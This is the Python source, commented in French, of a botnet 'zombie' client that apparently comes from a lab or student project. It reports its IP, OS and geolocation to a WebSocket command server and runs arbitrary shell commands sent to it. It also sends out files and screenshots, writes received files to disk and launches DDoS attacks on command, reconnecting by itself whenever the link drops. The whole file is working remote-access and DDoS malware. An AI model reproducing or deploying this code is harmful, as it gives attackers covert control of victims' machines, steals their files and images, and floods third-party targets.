import os
import platform
import time
import json
import threading
import subprocess
import logging
from websocket import create_connection, WebSocket
import geocoder
import uuid

from client.modules.ddos import DDoSAttack


# Configuration du serveur
SERVER_URL = "http://172.20.10.2:8000"
ZOMBIE_ID = f"zombie-{uuid.uuid4().hex[:6]}"
WEBSOCKET_URL = f"ws://172.20.10.2:8000/ws/{ZOMBIE_ID}"

# Configuration des logs
logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s")

def get_check_in_info():
    """Récupère les informations de géolocalisation et système pour le check-in."""
    try:
        g = geocoder.ip('me')
        return {
            "id": ZOMBIE_ID,
            "ip": g.ip if g else "Inconnue",
            "os": platform.system(),
            "geolocation": {
                "latitude": g.latlng[0] if g and g.latlng else 0,
                "longitude": g.latlng[1] if g and g.latlng else 0,
                "city": g.city if g else "Inconnue",
                "country": g.country if g else "Inconnue",
            },
        }
    except Exception as e:
        logging.error(f"Erreur lors de la récupération des informations de géolocalisation : {e}")
        return {
            "id": ZOMBIE_ID,
            "ip": "Inconnue",
            "os": platform.system(),
            "geolocation": {
                "latitude": 0,
                "longitude": 0,
                "city": "Inconnue",
                "country": "Inconnue",
            },
        }

def execute_command(command, ws):
    try:
        if command.startswith("upload:"):
            file_name = command.split(":", 1)[1].strip()
            if os.path.exists(file_name):
                with open(file_name, "rb") as f:
                    ws.send_binary(f.read())
                ws.send(f"result:Fichier {file_name} envoyé")
            else:
                ws.send(f"result:Fichier {file_name} introuvable")
        elif command.startswith("download:"):
            file_name = command.split(":", 1)[1].strip()
            content = ws.recv()  # Attente du fichier
            with open(file_name, "wb") as f:
                f.write(content)
            ws.send(f"result:Fichier {file_name} reçu")
        elif command == "screenshot":
            result = take_screenshot(ws)
            ws.send(f"result:{result}")
        elif command.startswith("ddos:"):
            # Affiche la commande reçue pour débogage
            print(f"[DEBUG] Commande brute reçue : {command}")

            # Suppression du préfixe 'ddos:' et découpage
            clean_command = command[len("ddos:"):].strip()  # Nettoyer la commande
            parts = clean_command.split()
            print(f"[DEBUG] Parties extraites : {parts}")  # Debug

            if len(parts) != 5:  # Attente des 5 arguments après 'ddos:'
                ws.send(f"result:Erreur : Format invalide. Commande attendue : ddos:<target> <port> <threads> <duration> <attack_type>")
                return

            # Extraction des parties de la commande
            target, port, threads, duration, attack_type = parts
            print(f"[DEBUG] Exécution : target={target}, port={port}, threads={threads}, duration={duration}, attack_type={attack_type}")

            # Lancer l'attaque DDoS
            ddos = DDoSAttack(target, int(port), int(threads), int(duration))
            ddos.start_attack(attack_type)
            ws.send(f"result:DDoS attack started on {target}:{port} with {threads} threads for {duration} seconds using {attack_type} attack")
        else:
            # Gestion des autres commandes
            result = subprocess.run(command, shell=True, text=True, capture_output=True)
            if result.returncode == 0:
                ws.send(f"result:{result.stdout.strip()}")
            else:
                ws.send(f"result:Erreur: {result.stderr.strip()}")
    except Exception as e:
        ws.send(f"result:Erreur : {str(e)}")




def take_screenshot(ws):
    """Prend une capture d'écran et l'envoie via WebSocket."""
    try:
        import pyautogui
        file_name = f"screenshot_{ZOMBIE_ID}.png"
        screenshot = pyautogui.screenshot()
        screenshot.save(file_name)
        with open(file_name, "rb") as f:
            ws.send_binary(f.read())
        os.remove(file_name)
        return "Capture envoyée"
    except Exception as e:
        logging.error(f"Erreur lors de la capture d'écran : {e}")
        return "Erreur lors de la capture d'écran"


def start_websocket():
    """Établit une connexion WebSocket et écoute les commandes."""
    while True:
        try:
            logging.info("Connexion au serveur WebSocket...")
            ws = create_connection(WEBSOCKET_URL)
            ws.send(f"check_in:{json.dumps(get_check_in_info())}")
            logging.info(f"Connecté au serveur WebSocket en tant que {ZOMBIE_ID}")

            # Envoi périodique de check-in pour maintenir last_seen à jour
            def send_periodic_check_in():
                while True:
                    try:
                        ws.send(f"check_in:{json.dumps(get_check_in_info())}")
                    except WebSocket.ConnectionClosed:
                        break
                    time.sleep(30)

            # Lancer un thread pour envoyer régulièrement des check-ins
            check_in_thread = threading.Thread(target=send_periodic_check_in, daemon=True)
            check_in_thread.start()

            while True:
                try:
                    message = ws.recv()
                    execute_command(message, ws)
                except WebSocket.ConnectionClosed:
                    logging.warning("Connexion WebSocket fermée. Reconnexion...")
                    break
                except Exception as e:
                    logging.error(f"Erreur lors de la réception du message : {e}")
        except Exception as e:
            logging.error(f"Erreur WebSocket : {e}")
            time.sleep(5)


# Lancement du thread WebSocket
websocket_thread = threading.Thread(target=start_websocket, daemon=True)
websocket_thread.start()

# Boucle principale pour le maintien en vie
while True:
    time.sleep(30)
